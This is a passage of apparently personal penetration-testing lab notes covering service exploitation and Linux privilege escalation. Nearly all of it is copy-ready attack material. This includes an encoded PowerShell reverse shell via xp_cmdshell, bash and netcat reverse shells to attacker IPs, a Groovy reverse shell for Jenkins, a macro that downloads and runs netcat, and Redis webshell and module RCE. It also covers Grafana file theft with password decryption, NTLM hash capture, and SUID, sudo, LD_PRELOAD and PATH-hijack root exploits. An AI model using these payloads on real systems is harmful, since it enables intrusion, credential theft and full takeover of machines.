xp_cmdshell powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0ACAAUwB5AHMAdABlAG0ALgBOAGUAdAAuAFMAbwBjAGsAZQB0AHMALgBUAEMAUABDAGwAaQBlAG4AdAAoACIAMQAwAC4AMQAwAC4AMQA0AC4AMQAzADgAIgAsADQANAA0ADQAKQA7ACQAcwB0AHIAZQBhAG0AIAA9ACAAJABjAGwAaQBlAG4AdAAuAEcAZQB0AFMAdAByAGUAYQBtACgAKQA7AFsAYgB5AHQAZQBbAF0AXQAkAGIAeQB0AGUAcwAgAD0AIAAwAC4ALgA2ADUANQAzADUAfAAlAHsAMAB9ADsAdwBoAGkAbABlACgAKAAkAGkAIAA9ACAAJABzAHQAcgBlAGEAbQAuAFIAZQBhAGQAKAAkAGIAeQB0AGUAcwAsACAAMAAsACAAJABiAHkAdABlAHMALgBMAGUAbgBnAHQAaAApACkAIAAtAG4AZQAgADAAKQB7ADsAJABkAGEAdABhACAAPQAgACgATgBlAHcALQBPAGIAagBlAGMAdAAgAC0AVAB5AHAAZQBOAGEAbQBlACAAUwB5AHMAdABlAG0ALgBUAGUAeAB0AC4AQQBTAEMASQBJAEUAbgBjAG8AZABpAG4AZwApAC4ARwBlAHQAUwB0AHIAaQBuAGcAKAAkAGIAeQB0AGUAcwAsADAALAAgACQAaQApADsAJABzAGUAbgBkAGIAYQBjAGsAIAA9ACAAKABpAGUAeAAgACQAZABhAHQAYQAgADIAPgAmADEAIAB8ACAATwB1AHQALQBTAHQAcgBpAG4AZwAgACkAOwAkAHMAZQBuAGQAYgBhAGMAawAyACAAPQAgACQAcwBlAG4AZABiAGEAYwBrACAAKwAgACIAUABTACAAIgAgACsAIAAoAHAAdwBkACkALgBQAGEAdABoACAAKwAgACIAPgAgACIAOwAkAHMAZQBuAGQAYgB5AHQAZQAgAD0AIAAoAFsAdABlAHgAdAAuAGUAbgBjAG8AZABpAG4AZwBdADoAOgBBAFMAQwBJAEkAKQAuAEcAZQB0AEIAeQB0AGUAcwAoACQAcwBlAG4AZABiAGEAYwBrADIAKQA7ACQAcwB0AHIAZQBhAG0ALgBXAHIAaQB0AGUAKAAkAHMAZQBuAGQAYgB5AHQAZQAsADAALAAkAHMAZQBuAGQAYgB5AHQAZQAuAEwAZQBuAGcAdABoACkAOwAkAHMAdAByAGUAYQBtAC4ARgBsAHUAcwBoACgAKQB9ADsAJABjAGwAaQBlAG4AdAAuAEMAbABvAHMAZQAoACkA
```
we get reverse shell back
##### ==🔴Look for files around ==

ex. look in 
```
C:\SQL2019
```
if you can find any `.INI` files with usernames and password

##### ==🔴Force NTLM authentication ==

The SQL Server can be induced to request a network resource. This causes its service account to authenticate to your machine, allowing you to capture the NetNTLMv2 challenge-response in your own lab.

Find your VPN interface address:
```
ip -br addr
```
Start Responder on the VPN interface:
```
sudo responder -I tun0
```
In a separate terminal, reconnect to MSSQL and execute:
```
EXEC master..xp_dirtree '\\YOUR_TUN0_IP\share';
```
Replace `YOUR_TUN0_IP` with your actual VPN IP.

Why this works: SQL Server attempts to access the SMB path. If its service account authenticates using NTLM, Responder may capture the account's NetNTLMv2 response.

Look for a captured entry identifying `sql_svc` in the Responder output. Save the complete hash in a file, for example `sql_svc.hash`.

##### ==🔴SQL Server error logs ==

SQL Server error logs can contain sensitive information accidentally recorded during failed authentication attempts.

From the WinRM session, enumerate files and search likely SQL Server locations:
```
Get-ChildItem -Path C:\ -Filter ERRORLOG* -Recurse -ErrorAction SilentlyContinue
```
Inspect relevant logs:
```
Get-Content "C:\Path\To\ERRORLOG.BAK"
```
Replace the example path with the actual file location you discover.
Look for SQL login failures, particularly entries where a user has mistakenly supplied a password as a username.

#### ==🔵PostgreSQL (Port 543X)==

try default credentials to log in :  postgres:postgres
change port and IP here
```
psql -h 192.168.178.47 -p 5437 -U postgres
```
when prompted for password : `postgres`

First, we create a new table that allows us to execute commands.
```
DROP TABLE IF EXISTS cmd_exec;  

CREATE TABLE cmd_exec(cmd_output text);
```

Next, we create a payload file at `/tmp`, then run it with bash to connect back to our netcat listener.

On kali : 
```
nc -nvlp 5437
```

```
COPY cmd_exec FROM PROGRAM 'echo "sh -i >& /dev/tcp/192.168.45.185/5437 0>&1" > /tmp/poo.sh';  

COPY cmd_exec FROM PROGRAM '/bin/bash /tmp/poo.sh';
```
we get reverse shell

#### ==🔵Jenkins :==

Brute force the login form using hydra
with username as `admin`

Once Hydra discovers the valid credentials, log in:
We now have access to the Jenkins dashboard.

Jenkins provides a Script Console that allows administrators to execute Groovy scripts on the Jenkins server.
Navigate to:
```
Manage Jenkins → Script Console
```
The console allows arbitrary command execution with the privileges of the Jenkins process.

start a listener on Kali:
```
nc -lvnp 4445
```
Get your VPN IP:
```
ip -br a
```

In the Jenkins Script Console, execute the following Groovy reverse shell:
change `"YOUR_TUN0_IP"` here
```
String host="YOUR_TUN0_IP";
int port=4445;
String cmd="/bin/bash";

Process p=new ProcessBuilder(cmd)
    .redirectErrorStream(true).start();

Socket s=new Socket(host,port);

InputStream pi=p.getInputStream(),
pe=p.getErrorStream(),
si=s.getInputStream();

OutputStream po=p.getOutputStream(),
so=s.getOutputStream();

while(!s.isClosed()){
    while(pi.available()>0)so.write(pi.read());
    while(pe.available()>0)so.write(pe.read());
    while(si.available()>0)po.write(si.read());

    so.flush();
    po.flush();
    Thread.sleep(50);

    try{
        p.exitValue();
        break;
    }catch(Exception e){}
}

p.destroy();
s.close();
```
Click Run.
Our Netcat listener should receive a connection.

Check whether we are inside a Docker container:
```
ls -la /.dockerenv
```
The presence of `/.dockerenv` indicates that we are operating inside a Docker container.

Now investigate `/opt`:
```
cd /opt
ls -la
```

==🔴REMEMBER TO RETURN TO THE PREVIOUS USER IF YOU FOUND ANY CREDENTIALS HERE AND THEN TRY IT ON THE ORIGINAL USER THROUGH WHICH YOU PIVOTED TO JENKINS IN THE FIRST PLACE
Return to the SSH session running as `<ORIGINAL USERNAME>` on the original target machine.==

#### ==🔵Squid Proxy :==

configure FoxyProxy extension 
with port number and ip address of victim machine 
and then load the website 
remember to turn off also when visiting other websites
#### ==🔵Macro :==

```vb
Sub MyMacro
	Dim str as String
	str = "cmd.exe /c certutil -f -urlcache http://10.10.14.21/nc64.exe C:\Programdata\nc.exe && C:\Programdata\nc64.exe -e cmd.exe 10.10.14.21 4445"
	Shell(str)
End Sub
```

Alternative: Automating with Metasploit
Metasploit has a module that auto-generates a malicious `.odt` with cross-platform VBA payloads (Windows, macOS, Linux).
Generate the Payload : 
```bash
msfconsole
use exploit/multi/fileformat/openoffice_document_macro
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.10.14.21
set LPORT 4445
run
```
This outputs a ready-to-upload `.odt` file.

Catch the Shell :
```bash
use multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.10.14.21
set LPORT 4445
run
```
Once the bot opens the document → Metasploit catches the staged connection → **Meterpreter session opened**.
```
sessions -i 1
```
#### ==🔵Redis== 

##### ==🔴Only Redis 4.x/5.x : RCE==


download the 2 repos : 
```
git clone https://github.com/Ridter/redis-rce.git

git clone https://github.com/n0b0dyCN/RedisModules-ExecuteCommand.git
```

install requirements
```
┌──(kali㉿kali)-[~/Downloads/redis-rce]
└─$ pip install -r requirements.txt --break-system-packages
```
then copy the python exploit script from this folder to the other repo folder
```
cp redis-rce.py ~/Downloads/RedisModules-ExecuteCommand
```


go to the repo
```
cd RedisModules-ExecuteCommand
```
Open module.c
```
nano src/module.c
```
At the top, you'll see the existing includes. Add:
```
#include <string.h>
#include <arpa/inet.h>
```
make
```
make
```

run the command
```
./redis-rce.py --rhost 192.168.168.69 --rport 6379 --lhost 192.168.45.249 --lport 6379 -f ../RedisModules-ExecuteCommand/module.so -v
```

```
python3 redis-rce.py --rhost 192.168.143.69 --rport 6379 --lhost 192.168.45.197 --lport 6379 -f module.so -v
```

```
rlwrap -cAr nc -lvnp 8080
```

```
[+] What do u want ? [i]nteractive shell or [r]everse shell or [e]xit: r
[*] Open reverse shell...
[*] Reverse server address: 192.168.45.197
[*] Reverse server port: 8080
```

---------

OR , IF ABOVE ONE DOESN'T WORK : 

```
git clone https://github.com/jas502n/Redis-RCE  

cd Redis-RCE  

python redis-rce.py -r <TargetIP> -p <TargetPort> -L <ListenerIP> -P <ListenerPort> -f exp_lin.so
```

Use `<ListenerPort>` as 80 here , or try all till one works 

##### ==🔴Redis and LFI==

after you confirmed a LFI , by reading `/etc/passwd` , then
Read the Redis configuration:
```
curl "http://192.168.142.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/etc/redis/redis.conf" | grep -i "requirepass"
```

Look for:
```
requirepass Ready4Redis?
```
Credential recovered
Redis password: `Ready4Redis?`

Redis exploitation – Initial access
Connect to Redis:
```
redis-cli -h $IP -p 6379 -a 'Ready4Redis?'
```
Check authentication:
```
PING
```
Expected:
```
PONG
```

The objective is to abuse Redis file-writing functionality to create a PHP webshell in `/opt/redis-files/`.
First, check the writable directory from the Redis configuration and filesystem enumeration. The Redis service can write to `/opt/redis-files/`, while Apache can read files there.

Configure Redis:
```
CONFIG SET dir /opt/redis-files/
CONFIG SET dbfilename shell.php
SET payload "<?php system($_GET['cmd']); ?>"
SAVE
```
This writes Redis's database dump to:
```
/opt/redis-files/shell.php
```

Important: Redis serializes its database when saving. The dump is not necessarily a clean PHP file. If the PHP payload does not execute, use a Redis-to-webshell technique that produces a valid PHP file rather than assuming `SAVE` creates one.

Trigger the webshell
Test remote command execution:
change the ip and the website link here : 
```
curl "http://$IP/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/opt/redis-files/shell.php&cmd=id" --output - 
```
Expected output:
```
uid=1000(alice) gid=1000(alice)
```
We now have command execution as `alice`.

Obtain reverse shell
On Kali, start a listener:
```
nc -lvnp 4444
```
Trigger the reverse shell:
```
curl "http://$IP/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/opt/redis-files/shell.php&cmd=bash+-c+'bash+-i+>%26+/dev/tcp/<LHOST>/<LPORT>+0>%261'"
```

```
curl "http://192.168.142.166/wp-content/plugins/site-editor/editor/extensions/pagebuilder/includes/ajax_shortcode_pattern.php?ajax_path=/opt/redis-files/shell.php&cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.45.192/4444+0>%261'"
```

revshell :
```
/opt/redis-files/shell.php&cmd=bash+-c+'bash+-i+>%26+/dev/tcp/<LHOST>/<LPORT>+0>%261'
```
Stabilize the shell:
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
Verify:
```
id
whoami
```

##### ==🔴Redis and FTP==

Build a malicious Redis module

On Kali:
```
git clone https://github.com/n0b0dyCN/RedisModules-ExecuteCommand
```
Navigate into the directory:
```
cd RedisModules-ExecuteCommand
```
Compile the module:
```
make
```
The compiled shared object is:
```
src/module.so
```
Copy it into the current directory:
```
cp src/module.so .
```


==🔴IF ERROR : ==
Fix the missing headers
You're already inside:
```
~/Downloads/RedisModules-ExecuteCommand
```
Open the source file:
```
nano src/module.c
```
At the beginning, you'll see existing includes similar to:
```
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <netinet/in.h>
```
Add the missing headers:
```
#include <string.h>
#include <arpa/inet.h>
```
Save
Compile again
Run:
```
make clean
make
```
If `make clean` isn't supported, simply run:
```
make
```
If compilation succeeds, you should see `module.so`.


Upload the module through anonymous FTP
Connect again:
```
ftp $IP
```
Navigate to the writable directory:
```
cd pub
```
Upload the module:
```
put module.so
```
Expected output:
```
226 Transfer complete.
```
With the default vsftpd directory configuration, the uploaded file should be accessible at:
```
/var/ftp/pub/module.so
```
This path must be verified if the configuration differs.

Load the malicious module into Redis
Connect to Redis:
```
telnet $IP 6379
```
Execute:
```
MODULE LOAD /var/ftp/pub/module.so
```
Expected response:
```
+OK
```
The malicious module is now loaded into Redis.

Execute commands through Redis
Test command execution:
```
system.exec "id"
```
Expected output:
```
uid=1000(pablo) gid=1000(pablo) groups=1000(pablo)
```
Initial access obtained
We have command execution as the user `pablo`.

Obtain a reverse shell
On Kali, start a listener:
```
rlwrap -cAr nc -lvnp 6379
```
From the Redis connection, execute:
```
system.exec "bash -i >& /dev/tcp/<KALI IP>/6379 0>&1"
```
Replace `ATTACKER_IP` with your Kali VPN IP.
Verify access:
```
id
whoami
```


##### ==🔴General==

```
redis-cli -h <IP> # to connect to the server

after connecting : 
info                            # to get information/details about the server
SELECT <database_index>         # select databse
keys *                          # to key all key names
get <Key name>                  # to get value of the key 
config get dir                  # to get config directory for redis
config set dir /var/lib/redis/.ssh>  # to set a new directory

ssh-keygen -t ed25519           # to make new kali pub ssh key (run as kali user)
ls -la ~/.ssh/     # to see kali public ssh key 
( echo -e "\n\n"; cat ~/.ssh/id_ed25519.pub; echo -e "\n\n") > id_rsa.pub   # to make it in format which redis accepts it 

cat id_rsa.pub | redis-cli -h <redis ip> -x set <new key name> # make a new key

config set dbfilename "authorized_keys"    # write our key to redis disk 
save                                       # to save the file now

ssh redis@<redis ip> -i ~/.ssh/<private key>  # ssh into redis from kali 
```

#### ==🔵ident (port 113)==

to get the usernames : 
try for every port number open on that IP
```
ident-user-enum <TARGET IP> <PORT NUMBER>
```

#### ==🔵RDP Brute-Force with Hydra==

```
hydra -l Administrator -P /usr/share/wordlists/rockyou.txt \
      rdp://192.168.100.55 -t 4 -V
```
#### ==🔵Icecast==

```
8000/tcp  open  http         Icecast streaming media server
```

check if `RPORT` is set correctly as per service or not
```
msfconsole
search icecast
msf > use 0
show options
set RHOSTS 10.48.173.202
set LHOST 192.168.142.71
run
shell
```

#### ==🔵Apache Jserv (Port 8009)==

```
8009/tcp open  ajp13      Apache Jserv (Protocol v1.3)
```

```
msfconsole
search Jserv
msf > use 0
show options
set RHOSTS 10.48.173.202
run
```

#### ==🔵Grafana (Port 3000)==

The exploit demonstrates LFI
For example, retrieve the Linux user list:
```
curl --path-as-is \
"http://192.168.180.181:3000/public/plugins/alertlist/../../../../../../../../etc/passwd"
```
Look for the `sysadmin` account.

Retrieve Grafana database
The Grafana database contains encrypted datasource credentials.
Download it:
```
curl --path-as-is \
"http://192.168.180.181:3000/public/plugins/alertlist/../../../../../../../../var/lib/grafana/grafana.db" \
-o grafana.db
```
You now have the database locally.

You also need the Grafana configuration file:
```
curl --path-as-is \
"http://192.168.180.181:3000/public/plugins/alertlist/../../../../../../../../etc/grafana/grafana.ini" \
-o grafana.ini
```

Kali Linux, it comes pre-installed with a GUI SQLite Browser, so if you go to your applications and search for it, it should come right up.
in kali linux apps , open : sqlitebroswer > open database (select grafana.db)
go to browse data tab and go down to the data_source table we’ll find the password hash for the sysadmin user.

```
{"basicAuthPassword":"anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w=="}
```

The decryptor requires:
- `grafana.db`
- `grafana.ini`
- and the password we got

Clone the Grafana decryptor:
```
git clone https://github.com/Sic4rio/Grafana-Decryptor-for-CVE-2021-43798.git
```
Install requirements:
```
cd Grafana-Decryptor-for-CVE-2021-43798

pip install -r requirements.txt
```
Run:
```
python3 decrypt.py
```
The script extracts the datasource password and decrypts it using the Grafana `secret_key`.

```
? Enter the datasource password: anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV
4w==
/home/kali/Downloads/Grafana-Decryptor-for-CVE-2021-43798/decrypt.py:55: CryptographyDeprecationWarning: CFB has been moved to cryptography.hazmat.decrepit.ciphers.modes.CFB and will be removed from cryptography.hazmat.primitives.ciphers.modes in 49.0.0.
  decryptor = Cipher(algorithms.AES(block), modes.CFB(iv), backend=default_backend()).decryptor()
[*] grafanaIni_secretKey= SW2YcwTIb9zpOOhoPsMm
[*] DataSourcePassword= anBneWFNQ2z+IDGhz3a7wxaqjimuglSXTeMvhbvsveZwVzreNJSw+hsV4w==
[*] plainText= SuperSecureP@ssw0rd
```

here , we get the password : 
```
[*] plainText= SuperSecureP@ssw0rd
```

Now we can ssh directly using sysadmin as our user and the password we just cracked
```
ssh sysadmin@192.168.213.181
```
Use `bash -i` to spawn an interactive shell.

#### ==🔵Confluence (Port 8090)==

The version number will be on bottom : 
```
Powered by Atlassian Confluence 7.13.6
```

Google : `atlassian confluence 7.13.6 exploit`

```
git clone https://github.com/jbaines-r7/through_the_wire
```
run : 
```
python3 through_the_wire.py --rhost 192.168.143.41 --rport 8090 --lhost 192.168.45.197 --protocol http:// --reverse-shell
```
#### ==🔵Gitea (Port 3000)==

Gitea Version 1.7.5

#### ==🔵Passback Attack ==

On PASSBACK's desktop we find a tooling folder:
```
C:\Users\cds\Desktop\tools\
```

open `pmcon.exe`

This host is configured to perform an **authenticated "pass-back"** — it sends credentials to a configured network address. We will redirect those credentials to ourselves.

It will have these fields : 
```
IP : 
Port : 
Username : 
Password : 
```
leave the username and password as it is

Capture the privileged credential PASSBACK sends out.
On the machine which is in the internal network itself run on it : 

listener : 
```
nc -lvnp 8000
```
enter connect on the passback application :
you will get connection back with credentials : 
```bash
Listening on [0.0.0.0] (family 0, port 8000)
Connection from 10.10.10.35 50512 received!
administrator@domainname
<password>
```

## ==🟢Opening File Types : ==

#### ==🔵Database file found (.db)==

open database :
```
sqlitebrowser ma.db
```

#### ==🔵Opening .xlsx files :==

install LibreOffice
```
sudo apt update
sudo apt install --reinstall libreoffice libreoffice-calc
```

Open file :
```
sudo libreoffice --calc /mnt/new_back/employee_status.xlsx
```

#### ==🔵Opening .ods files :==

Open with LibreOffice Calc
```
sudo apt update
sudo apt install libreoffice-calc
libreoffice --calc employee_status.ods
```

If LibreOffice gives you the earlier `oosplash: not found` error, reinstall its core components:
```
sudo apt install --reinstall libreoffice-core libreoffice-calc
```

## ==🟢OSINT : ==

Search the websites for all names of people and emails 

get the email pattern 
for ex. 
```
firstname@domainname.com
```

search up on linkedin for more members and its clues

# ==🟣Linux Privilege Escalation==

Linux has `tmp` folder , which is world writeable
```
cd /tmp
```

GTFO Bins Wayback : [Link](https://web.archive.org/web/20260102075820/https://gtfobins.github.io/#view)

Find Flag 
```
find / -name "local.txt" 2>/dev/null
find / -name "proof.txt" 2>/dev/null
```

### ==🔴Methodology : ==

1. [ ] run linpeas
2. [ ] check carefully if you found db password
3. [ ] check for password reuse for any password you find 
4. [ ] try `su <username>`
- [ ] and enter the same database password
5. [ ] sudo `sudo -l`
6. [ ] suid `find / -user root -perm /4000 2>/dev/null`
7. [ ] password reuse : `su <username>`
- [ ] then enter the same password as the username 
8. [ ] If you got shell through wordpress : Browsing `/var/www/html` shows a db.php file. Reading the contents of this provides us with login information for MySQL.
9. [ ] if you got shell through a cms/web application with a exploit name , check for the `<CMS configuration file>` location and see it's configuration file if there is a username and password , and use it for horizontal/vertical privilege escalation , check if it's password reuse
10. [ ] check if `/etc/passwd` is writeable :
11. [ ] kernel exploits
12. [ ] check if internal services are running
13. [ ] ssh keys
14. [ ] check after `id` which group you are in , `docker` or `disk`
15. [ ] always check `/opt` also ; see if has any scripts running , `ls -la` to check if root is running it , or it has any suid/sgid binaries present , or if it has any zip file present to be cracked or any `backup/` folder (transfer to kali and crack hash then password reuse)
16. [ ] crontabs check (everything after `# -> commented out lines` ends is a cron)
17. [ ] run process spy (pspy) , look for scripts running as root and check your permissions on them `ls -la <script path>`
18. [ ] Capabilities `getcap -r / 2>/dev/null`
19. [ ] Any mention of any tool in a script, always search for any known exploits
20. [ ] The `ss -ntlpu` command reveals a service listening on `127.0.0.1:8000` that was not visible in external port scans. To access this internal service, ligolo-ng creates a network tunnel from the compromised machine to the attacker's Kali system.

### ==🔵Linpeas : ==

Linpeas : 
```
https://github.com/peass-ng/PEASS-ng/releases
```
download "linpeas.sh" to victim machine
```
cd /tmp
python3 -m http.server 80
curl http://192.168.142.71/linpeas.sh -o linpeas.sh
chmod +x linpeas.sh
./linpeas.sh
```

==🔴Check these also specifically :==

You have write privileges over `<path>` 

Other Interesting Files for any `.txt` file , `cat` them

`ls /opt`

carefully see running processes also , match it iwth SUID

Searching passwords in history files

### ==🔵SUDO exploitation : ==

==🔴USE SUDO BEFORE THE COMMANDS HERE==

to check :
```
sudo -l
```

Examples :
```
dosbox , tar
```

If it says this , you can execute all the commands , directly do sudo su here
```
    (ALL : ALL) ALL
    (ALL) NOPASSWD: ALL
```
#### ==🟢Examples : ==

##### ==🟢tar==

If you have : 
```
/usr/bin/tar -czvf /tmp/backup.tar.gz *
```

check `username` and `file .gz` name here
```
cd /home/<YOUR USERNAME> 
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > runme.sh  
chmod +x runme.sh  
echo "" > '--checkpoint=1'  
echo "" > '--checkpoint-action=exec=sh runme.sh'  
sudo /usr/bin/tar -czvf /tmp/backup.tar.gz *  
/tmp/bash -p  
id
```

##### ==🟢dosbox==

Check [GTFOBins](https://gtfobins.github.io/gtfobins/dosbox/#sudo) , add yourself `/etc/sudoers`, and after gaining root access, find the proof.txt file in /root.

```
[commander@nukem ~]$ LFILE='/etc/sudoers'
[commander@nukem ~]$ dosbox -c 'mount c /' -c "echo commander ALL=(ALL:ALL) ALL >>c:$LFILE" -c exit

[commander@nukem ~]$ sudo -s
[root@nukem ~]# cat proof.txt
```

#### ==🟢Writeable script : ==

If in original script , it imports a python library ex. `import wificontroller`
make that library in the same folder itself so it picks it from there

From your current `www-data` shell:
```
cat > /home/walter/wificontroller.py <<'EOF'
import os
os.setuid(0)
os.execl("/bin/bash", "bash", "-p")
EOF
```

Execute the sudo-authorized script
```
sudo /usr/bin/python /home/walter/wifi_reset.py
```

or if the script itself is writeable : 
```
cat > /home/walter/wifi_reset.py <<'EOF'
import os
os.setuid(0)
os.system("/bin/bash")
EOF
```

#### ==🟢Shell Escape Sequences : ==
programs "user" allowed to run via sudo
```
sudo -l 
```
go to gtfo bins
and use sudo before command as `sudo <command>`
##### ==🔵Examples : ==

###### ==🔵Backup files==

so we see we can run this script as sudo :
```
sudo /usr/bin/perl /home/itguy/backup.pl
```

so we first see the contents of the file
```
cat /home/itguy/backup.pl
```

it is executing another `.sh` script at another location
we check our permissions on the second script 
```
ls -la <path to second script>
```
if we can write on that script : 

replace the contents of that file with a reverse shell 
```
echo "sh -i >& /dev/tcp/<kali ip>/4444 0>&1" > "path to second script"
```
start listener
```
rlwrap -cAr nc -lvnp 4444
```

then run the initial script using sudo 
```
sudo /usr/bin/perl /home/itguy/backup.pl
```
well get root reverse shell back

#### ==🟢Environment Variables : ==
```
sudo -l 
```
Look for :
```
env_keep += LD_PRELOAD
env_keep += LD_LIBRARY_PATH
```

==🔵for LD_PRELOAD : ==
make exploit 
```
nano preload.c
```
paste code : 
```
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
        unsetenv("LD_PRELOAD");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```
compile it 
```
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so preload.c
```
This creates:
```
/tmp/preload.so
```
Then run one of the permitted programs while specifying the library:
```
sudo LD_PRELOAD=/tmp/preload.so program-name-here
#ex. any of the complete paths from the `sudo -l` list like "/usr/sbin/apache2"
# not all executables will work , try until one works
```

==🔵for LD<i>LIBRARY</i>PATH : ==
Find which shared libraries the target binary depends on after seeing from `sudo -l`
```
ldd /usr/sbin/apache2
# or you can use any executable path from `sudo -l` results
```
Pick a library name from this list — e.g. **`libcrypt.so.1`** ; not all libraries will work , try until one works
Create your own library : 
```
nano library_path.c
```
paste code : / Create the Malicious Shared Object : 
```
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```
compile it : 
```
gcc -o /tmp/libcrypt.so.1 -shared -fPIC library_path.c
#put the library name from the list we found out 
```
run : 
```
sudo LD_LIBRARY_PATH=/tmp apache2
# use same executable you choose in starting whose you saw library path for 
```

### ==🔵SUID Executables : ==

==🔴YOU DON'T NEED TO USE SUDO BEFORE THE COMMANDS HERE==

==🔴LOOK FOR THESE FIRST : ==
```
cp , wget , find , pkexec , reboot , shutdown , dosbox , dbus-daemon-launch-helper , fileS
```

==🔴If you dont know what the unknown binary does==

see which binary it actually is beneath it : 
for ex. here its `find` beneath `fileS` then go to GTFO bins to see for `find` binary
```
bash-5.1# /opt/fileS --version
/opt/fileS --version
find (GNU findutils) 4.8.0
```
==🔴If you dont know what the unknown binary does, see it's help== , if it has a website go to it
```
/opt/fileS --help                   
```

==🔴OR ==
```
strings <only last binary name>
```

Find un-common custom binaries :
for ex. in the `/home` folder : check if it has path in `/opt` 
go to that directory and see what it is

##### ==🟢SUID Binary PATH Hijacking : ==

we exploit a **SUID-root executable that calls another program without specifying its absolute path**.
The objective is to make the vulnerable executable run our malicious version of `chpasswd` instead of the legitimate system binary.

During enumeration, we discover an interesting executable has the SUID permission set :
```
/home/john/RESET_PASSWD
```
We need to understand what the executable does (`strings` extracts readable text from a binary.)
```
strings RESET_PASSWD
```
It has : 
```
echo kiero:kiero | chpasswd
```
In this case, we discover a reference to:
```
chpasswd
```
The important discovery is that `RESET_PASSWD` invokes `chpasswd`.
It uses:
```
chpasswd
```
rather than:
```
/usr/sbin/chpasswd
```
This introduces a PATH hijacking opportunity.

Modify PATH to prioritize `/tmp`
prepend `/tmp` to PATH:
```
export PATH=/tmp:$PATH
```
Verify:
```
echo $PATH
```
Now `/tmp` has the highest search priority.

A malicious `chpasswd` script containing a reverse shell payload is placed in `/tmp` and marked executable. When `RESET_PASSWD` executes with SUID root privileges, it invokes the attacker-controlled `chpasswd` instead of the legitimate binary:

Create malicious `chpasswd` in `/tmp`
```
echo '#!/bin/bash' > /tmp/chpasswd
echo 'bash -i >& /dev/tcp/192.168.45.156/4444 0>&1' >> /tmp/chpasswd
chmod +x /tmp/chpasswd
```

Execute SUID binary to trigger malicious chpasswd
```
./RESET_PASSWD
```
This grants a root shell

##### ==🟢Known exploits : ==

Find all the SUID/SGID executables on the Debian VM
```
find / -user root -perm /4000 2>/dev/null
```
Find known exploit for `versions` found of executables on searchsploit , Google, and GitHub
or go to GTFObins

```
#only if the upper one doesn't work
find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null
```

###### ==🔴fileS==

```
/opt/fileS . -exec /bin/bash -p \; -quit
```

###### ==🔴find==

```
/usr/bin/find . -exec /bin/sh -p \; -quit
```

###### ==🔴cp==

On the target:
```
cat /etc/passwd
```
Copy its contents to your Kali machine and save them:
```
nano passwd
```

Generate a password hash
On Kali:
```
openssl passwd -1
```
Enter a password when prompted and copy the generated hash.

Create a new root-level account entry:
Append this entry to the copied passwd file:
```
echo 'akshit:<GENERATED_HASH>:0:0:root:/root:/bin/bash' >> passwd
```

Transfer the modified passwd file
On Kali:
```
python3 -m http.server 8000
```

On the target:
```
cd /tmp
/usr/bin/wget http://YOUR_KALI_IP:8000/passwd -O /tmp/passwd
```

Overwrite the original passwd file
Use the SUID `cp` binary:
```
/bin/cp /tmp/passwd /etc/passwd
```
This abuses the elevated permissions of the SUID binary to modify `/etc/passwd`.

Switch to the new account
```
su akshit
```
Enter the password you selected when generating the hash.

###### ==🔴dbus-daemon-launch-helper==

Execute the SUID payload to spawn a root shell:
```
/usr/sbin/start-stop-daemon -n $RANDOM -S -x /bin/bash -- -p
```

###### ==🔴dosbox==

Run one by one : 
change `<YOUR CURRENT USERNAME>` here
```
LFILE='/etc/sudoers'

dosbox -c 'mount c /' -c "echo <YOUR CURRENT USERNAME> ALL=(ALL:ALL) ALL >>c:$LFILE" -c exit

sudo -s
```

###### ==🔴reboot :==

Find Service Config Files Which Are Writable
```
find / -writable -name "*.service" 2>/dev/null
```

here , we write to `/etc/systemd/system/pythonapp.service`

In the reverse shell : 
```
echo "[Unit]" > /etc/systemd/system/pythonapp.service
echo "Description=Python App" >> /etc/systemd/system/pythonapp.service
echo "After=network-online.target" >> /etc/systemd/system/pythonapp.service
echo "" >> /etc/systemd/system/pythonapp.service
echo "[Service]" >> /etc/systemd/system/pythonapp.service
echo "Type=simple" >> /etc/systemd/system/pythonapp.service
echo "WorkingDirectory=/home/cmeeks/restjson_hetemit" >> /etc/systemd/system/pythonapp.service
echo "ExecStart=nc 192.168.45.192 445 -e /bin/bash" >> /etc/systemd/system/pythonapp.service
echo "TimeoutSec=99999" >> /etc/systemd/system/pythonapp.service
echo "RestartSec=15s" >> /etc/systemd/system/pythonapp.service
echo "User=root" >> /etc/systemd/system/pythonapp.service
echo "ExecReload=nc 192.168.45.192 445 -e /bin/bash" >> /etc/systemd/system/pythonapp.service
echo "Restart=on-failure" >> /etc/systemd/system/pythonapp.service
echo "" >> /etc/systemd/system/pythonapp.service
echo "[Install]" >> /etc/systemd/system/pythonapp.service
echo "WantedBy=multi-user.target" >> /etc/systemd/system/pythonapp.service
```

start listener on kali : 
```
nc -nvlp 445
```

In the reverse shell : 
```
sudo /sbin/reboot
```
just wait now , after a while, we get a root shell.
###### ==🔴pkexec==

For `/pkexec` : https://github.com/ly4k/PwnKit (Use Manually option)
or https://github.com/joeammond/CVE-2021-4034/tree/main 
```
wget http://192.168.45.205/CVE-2021-4034.py
python3 CVE-2021-4034.py
```
###### ==🔴Backup : (Binary without a path / unquoted path)==

ex. `/home/archangel/secret/backup`

see all the strings present in the `backup` file
```
strings /home/archangel/secret/backup
```
we find this string in there:
```
cp /home/user/archangel/myfiles/* /opt/backupfiles
```
we notice that the full path of the `cp` binary is not mentioned
or unquoted

so we create our own version of `cp` and then put it in `/tmp` folder and then add the `/tmp` folder to our path so our own `cp` gets executed

```
